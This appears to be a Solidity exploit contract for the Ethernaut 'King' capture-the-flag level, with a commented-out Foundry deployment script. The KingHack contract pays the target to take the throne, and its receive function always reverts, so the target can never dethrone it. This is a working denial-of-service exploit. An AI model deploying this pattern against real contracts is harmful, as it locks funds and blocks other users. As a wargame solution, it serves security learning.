// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {King} from "z_levels/King.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";


// contract KingScript is Script{

//     King public king = King(payable(0x73379d8B82Fda494ee59555f333DF7D44483fD58));
//     King_mal public king_mal;

//     function run() external {
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         uint256 prize = king.prize();
//         address(king_mal).call{value: prize}("");
//         vm.stopBroadcast();
//     }
// }

contract KingHack{

    King king;

    constructor(address _target){
        king = King(payable (_target));
    }

    function attack() external payable {
        // uint256 prize = king.prize();
        (bool success,) = address(king).call{value: msg.value}("");
        require(success,"Failed");
    }

    function getPrize() external view returns (uint256){
        return king.prize();
    }

    receive() external payable {
        revert();
    }

}